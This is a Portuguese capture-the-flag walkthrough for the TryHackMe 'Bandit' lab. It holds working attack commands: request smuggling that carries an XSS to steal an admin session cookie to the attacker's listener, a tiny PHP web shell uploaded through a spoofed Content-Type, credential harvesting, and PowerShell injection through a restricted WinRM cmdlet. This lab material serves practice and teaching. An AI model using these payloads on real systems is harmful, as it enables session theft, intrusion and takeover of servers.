# Bandit - guia de resolução

Sala: [Bandit](https://tryhackme.com/room/bandit) · Tipo: Challenge / Network · Dificuldade: Hard

Este caminho foi reproduzido com a Kali local e a rede da sala. A AttackBox não é necessária. Os endereços da subnet mudam entre laboratórios; substitua os marcadores pelos valores mostrados na sua instância.

## 1. Registrar a entrada e localizar o servidor web

Inicie a rede da sala, conecte a Kali ao perfil VPN dessa rede e verifique o IP da interface VPN. A tarefa de registro indica um host terminado em `.250`, com `register:register`; informe a ele **o último octeto do IP da sua VPN**. Anote o endereço de entrada devolvido e os hosts Linux/Windows do diagrama.

```bash
ip -brief address
ssh register@<SUBNET>.250
nmap -Pn -sV -p 22,80,631,8002 <IP_ENTRADA>
```

Na instância testada, o IP devolvido pelo registro estava filtrado, enquanto o Linux do diagrama respondia nas portas 22, 80, 631 e 8002. Se ocorrer o mesmo, identifique o host com Apache Traffic Server na porta 80 dentro **da subnet da sua sala** e confirme o site com `Host: bandit.escape`:

```bash
nmap -Pn -p 80,8002 --open <SUBNET>.0/24
curl -I -H 'Host: bandit.escape' http://<IP_WEB>/
```

A porta 80 usa Apache Traffic Server (ATS) 7.1.1. A aplicação inclui `login.php` e `upload.php`; o upload inicialmente redireciona para o login.

## 2. Combinar XSS refletido com request smuggling

O parâmetro `filter` aparece no HTML sem escape adequado. Um valor começando por `">` sai do atributo HTML e permite executar JavaScript. No ATS, um cabeçalho `Content-Length :` (com espaço antes de `:`) é interpretado de forma diferente do backend quando combinado com `Transfer-Encoding: chunked`. O resultado é uma requisição HTTP extra que leva o XSS ao navegador do administrador.

Abra um listener na Kali. Use o IP **da interface VPN desta rede**, não o IP comum da máquina:

```bash
python3 -m http.server 9909 --bind <IP_VPN>
```

Em outro terminal, execute o [script de request smuggling](scripts/bandit_smuggle.py), passando o host web e o callback. O script codifica a URL e envia dez requisições; se necessário, repita uma vez e aguarde a visita do bot.

```bash
python3 scripts/bandit_smuggle.py <IP_WEB> <IP_VPN>:9909 10
```

O listener deve mostrar `/?c=PHPSESSID%3D...`. Decodifique o parâmetro `c` e confirme a sessão no upload:

```bash
curl -I -H 'Host: bandit.escape' \
  -b 'PHPSESSID=<COOKIE_DO_ADMIN>' \
  http://<IP_WEB>/upload.php
```

Uma resposta `200` indica acesso. Sem essa sessão, `upload.php` responde com redirecionamento.

## 3. Executar PHP pelo upload

O controle do navegador aceita apenas imagens, mas o servidor confia no `Content-Type` da parte multipart e impõe um limite muito pequeno ao conteúdo. Um script PHP de **15 bytes** passou no teste; uma versão de 48 bytes foi rejeitada com erro de tamanho. Crie o arquivo sem quebra de linha e envie-o com `Content-Type: image/png`:

```bash
printf '%s' '<?=`$_GET[0]`?>' > shell.php
wc -c shell.php
curl -s -H 'Host: bandit.escape' \
  -b 'PHPSESSID=<COOKIE_DO_ADMIN>' \
  -F 'file=@shell.php;type=image/png;filename=shell.php' \
  http://<IP_WEB>/upload-image.php
```

O servidor usa o MD5 do **nome original do arquivo** como nome no diretório de uploads, preservando a extensão PHP. Calcule o hash do nome escolhido e teste `id`:

```bash
printf '%s' shell.php | md5sum
curl -sG -H 'Host: bandit.escape' --data-urlencode '0=id' \
  http://<IP_WEB>/uploads/<MD5_DE_SHELL.PHP>.php
```

Com execução confirmada como `www-data`, leia `auth.php` dentro da aplicação. Ele contém o par `safeadmin`/senha usado no SSH do Linux:

```bash
curl -sG -H 'Host: bandit.escape' \
  --data-urlencode '0=cat /app/public/auth.php' \
  http://<IP_WEB>/uploads/<MD5_DE_SHELL.PHP>.php
ssh safeadmin@<IP_WEB>
cat ~/flag.txt
```

Anote a flag de usuário, preservando pontuação e maiúsculas.

## 4. Atravessar para o Windows por WinRM

O arquivo `/etc/hosts` do Linux aponta `bandit.corp` para o host Windows. A porta 5985 oferece WinRM. O Linux já possui `pwsh` e a biblioteca WSMan necessária. Na nossa Kali, `pwsh` não tinha essa biblioteca, por isso executamos os comandos **dentro do SSH de `safeadmin`**.

```bash
cat /etc/hosts | grep bandit.corp
nmap -Pn -p 5985 <IP_WINDOWS>
cat ~/.local/share/powershell/PSReadLine/ConsoleHost_history.txt
```

O histórico PowerShell pode trazer pistas da conta de help desk. Na instância testada, esse arquivo continha apenas quatro comandos sem a credencial. O par fixo `safeuserHelpDesk` / `Passw0rd` foi validado no endpoint do próprio laboratório. Inicie uma sessão na configuração **`testHelpDesksafe`**:

```powershell
$sec = ConvertTo-SecureString 'Passw0rd' -AsPlainText -Force
$cred = [pscredential]::new('safeuserHelpDesk', $sec)
$s = New-PSSession -ComputerName bandit.corp -Credential $cred `
  -ConfigurationName testHelpDesksafe -Authentication Negotiate
Invoke-Command -Session $s -ScriptBlock { Get-Command }
```

A sessão é restrita e oferece o cmdlet personalizado `Get-ServicesApplication`. Seu parâmetro `-Filter` avalia a subexpressão PowerShell `$(...)` apesar da restrição. Primeiro valide com `whoami`, depois liste o Desktop do administrador e leia `root.txt`:

```powershell
Invoke-Command -Session $s -ScriptBlock {
  Get-ServicesApplication -Filter '$(whoami)'
}
Invoke-Command -Session $s -ScriptBlock {
  Get-ServicesApplication -Filter '$(dir C:\Users\Administrator\Desktop)'
}
Invoke-Command -Session $s -ScriptBlock {
  Get-ServicesApplication -Filter '$(type C:\Users\Administrator\Desktop\root.txt)'
}
Remove-PSSession $s
```

O conteúdo aparece na mensagem de erro de `Select-Object`, porque a função tenta tratar o resultado como nome de propriedade. Remova o script PHP de teste e qualquer script temporário criado no host ao terminar.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | What is the user flag? | `THM{ALL...}` |
| 1 | 2 | What is the root flag? | `THM{FUL...}` |

## Arquivos auxiliares

- [bandit_smuggle.py](scripts/bandit_smuggle.py) - monta o conflito `Content-Length :` / `Transfer-Encoding` e entrega o XSS ao bot, com IP e callback informados por argumento.

## Referência técnica

- [Análise do request smuggling no Apache Traffic Server](https://regilero.github.io/english/security/2019/10/17/security_apache_traffic_server_http_smuggling/) - explica o conflito de interpretação dos cabeçalhos usado na etapa web.
